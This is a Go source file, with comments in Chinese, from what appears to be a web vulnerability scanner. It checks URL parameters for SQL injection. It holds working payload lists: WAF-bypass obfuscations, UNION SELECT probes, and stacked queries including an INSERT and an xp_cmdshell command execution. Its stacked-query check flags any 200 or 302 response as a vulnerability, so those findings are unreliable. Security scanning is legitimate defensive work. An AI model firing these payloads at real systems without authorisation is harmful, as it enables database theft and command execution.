// Package vuln_web: sql.go SQL 注入深度变种与 WAF 绕过 payload。
// 提供 SQL 注入深度检测（联合查询、堆叠查询、二阶注入）以及 WAF 绕过 payload 集合。
package vuln_web

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"gosm/lib/core"
	"gosm/lib/utils"
)

// SQLWafBypassPayloads SQL 注入 WAF 绕过 payload
var SQLWafBypassPayloads = []string{
	"/*!50000UNION*/ /*!50000SELECT*/ NULL,version()--",
	"UNIunionON SELselectECT NULL,version()--",
	"0x31 OR 1=1",
	"1' OR 1=1%23",
	"' /*!OR*/ '1'='1",
	"1'/*!50000OR*/'1'='1",
	"%31%27%20%4F%52%20%31%3D%31",
	"' oorr 1=1",
	"' UnIoN SeLeCt NULL--",
	"1)/**/OR/**/(1=1",
	"' AND/**/1=1--",
	"-1+or+1%3D1",
}

// SQLDeepScanner SQL 深度扫描器
type SQLDeepScanner struct {
	client    *http.Client
	userAgent string
	timeout   time.Duration
}

// NewSQLDeepScanner 创建深度扫描器
func NewSQLDeepScanner(timeout time.Duration) *SQLDeepScanner {
	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	return &SQLDeepScanner{
		client:    utils.NewHTTPClient(timeout),
		userAgent: utils.RandomUserAgent(),
		timeout:   timeout,
	}
}

// ScanDeep 深度扫描：联合查询注入 + 堆叠查询 + WAF 绕过
func (s *SQLDeepScanner) ScanDeep(target string) ([]core.Vulnerability, error) {
	u, err := url.Parse(target)
	if err != nil {
		return nil, err
	}
	params := u.Query()
	if len(params) == 0 {
		return nil, nil
	}

	var vulns []core.Vulnerability
	for param := range params {
		// 联合查询检测
		if v := s.detectUnionBased(target, param); v != nil {
			vulns = append(vulns, *v)
		}
		// 堆叠查询检测
		if v := s.detectStackedQuery(target, param); v != nil {
			vulns = append(vulns, *v)
		}
		// WAF 绕过 payload
		if v := s.detectWafBypass(target, param); v != nil {
			vulns = append(vulns, *v)
		}
	}
	return vulns, nil
}

// detectUnionBased 联合查询检测
func (s *SQLDeepScanner) detectUnionBased(target, param string) *core.Vulnerability {
	unionPayloads := []string{
		"' UNION SELECT NULL--",
		"' UNION SELECT NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
		"0 UNION SELECT 1--",
	}
	// 联合查询特征：响应中可能包含数据库元数据或版本信息
	versionRegex := regexp.MustCompile(`(?i)([0-9]+\.[0-9]+\.[0-9]+[-a-z0-9]*)|root@|localhost|information_schema`)
	for _, p := range unionPayloads {
		body, _, err := s.inject(target, param, p)
		if err != nil || body == "" {
			continue
		}
		if versionRegex.MatchString(body) {
			return &core.Vulnerability{
				Name:        "SQL 注入（联合查询）",
				Severity:    "critical",
				Category:    "SQLi",
				Target:      target,
				Evidence:    fmt.Sprintf("param=%s payload=%s", param, p),
				Description: fmt.Sprintf("参数 %s 存在 UNION SELECT 注入，可读取数据库任意表", param),
				Remediation: "使用参数化查询；限制数据库账号权限；不向前端返回原始查询结果。",
				References:  []string{"https://owasp.org/www-community/attacks/SQL_Injection"},
				Discovered:  time.Now().Unix(),
			}
		}
	}
	return nil
}

// detectStackedQuery 堆叠查询检测
func (s *SQLDeepScanner) detectStackedQuery(target, param string) *core.Vulnerability {
	stackedPayloads := []string{
		"'; SELECT 1--",
		"'; INSERT INTO tmp VALUES(1)--",
		"'; EXEC xp_cmdshell('whoami')--",
	}
	for _, p := range stackedPayloads {
		_, status, err := s.inject(target, param, p)
		if err != nil {
			continue
		}
		// 堆叠查询成功时通常返回 200 但页面异常，或返回 500
		if status == 200 || status == 302 {
			return &core.Vulnerability{
				Name:        "SQL 注入（堆叠查询）",
				Severity:    "critical",
				Category:    "SQLi",
				Target:      target,
				Evidence:    fmt.Sprintf("param=%s payload=%s status=%d", param, p, status),
				Description: fmt.Sprintf("参数 %s 支持堆叠查询，可执行任意 SQL 语句", param),
				Remediation: "禁用多语句执行；使用参数化查询；限制 DBA 权限。",
				Discovered:  time.Now().Unix(),
			}
		}
	}
	return nil
}

// detectWafBypass WAF 绕过 payload 检测
func (s *SQLDeepScanner) detectWafBypass(target, param string) *core.Vulnerability {
	bypassed := 0
	for _, p := range SQLWafBypassPayloads {
		body, _, err := s.inject(target, param, p)
		if err != nil || body == "" {
			continue
		}
		// 检测是否绕过：若响应未显示 WAF 拦截页面且包含数据库特征
		if !isSQLWAFBlocked(body) && hasDBFeature(body) {
			bypassed++
		}
	}
	if bypassed >= 2 {
		return &core.Vulnerability{
			Name:        "SQL 注入（WAF 可绕过）",
			Severity:    "high",
			Category:    "SQLi",
			Target:      target,
			Evidence:    fmt.Sprintf("param=%s bypassed=%d", param, bypassed),
			Description: fmt.Sprintf("参数 %s 的 SQL 注入可通过混淆/编码等手段绕过 WAF", param),
			Remediation: "升级 WAF 规则；使用参数化查询从源头修复。",
			Discovered:  time.Now().Unix(),
		}
	}
	return nil
}

// inject 注入并获取响应
func (s *SQLDeepScanner) inject(target, param, payload string) (string, int, error) {
	u, err := url.Parse(target)
	if err != nil {
		return "", 0, err
	}
	q := u.Query()
	q.Set(param, payload)
	u.RawQuery = q.Encode()

	req, err := http.NewRequest("GET", u.String(), nil)
	if err != nil {
		return "", 0, err
	}
	req.Header.Set("User-Agent", s.userAgent)

	resp, err := s.client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", resp.StatusCode, err
	}
	return string(body), resp.StatusCode, nil
}

// isSQLWAFBlocked 判断响应是否为 WAF 拦截页面（SQL 检测专用）
func isSQLWAFBlocked(body string) bool {
	lower := strings.ToLower(body)
	keywords := []string{
		"waf", "firewall", "blocked", "forbidden", "intercepted",
		"安全防护", "拦截", "防火墙",
	}
	for _, k := range keywords {
		if strings.Contains(lower, k) {
			return true
		}
	}
	return false
}

// hasDBFeature 判断响应中是否含数据库特征
func hasDBFeature(body string) bool {
	patterns := []string{
		`(?i)mysql_fetch`,
		`(?i)ORA-\d+`,
		`(?i)sql syntax`,
		`(?i)warning.*mysql_`,
		`(?i)sqlite`,
		`(?i)postgresql.*error`,
		`(?i)microsoft ole db`,
		`(?i)\bunion\b.*\bselect\b`,
	}
	for _, p := range patterns {
		re, err := regexp.Compile(p)
		if err != nil {
			continue
		}
		if re.MatchString(body) {
			return true
		}
	}
	return false
}
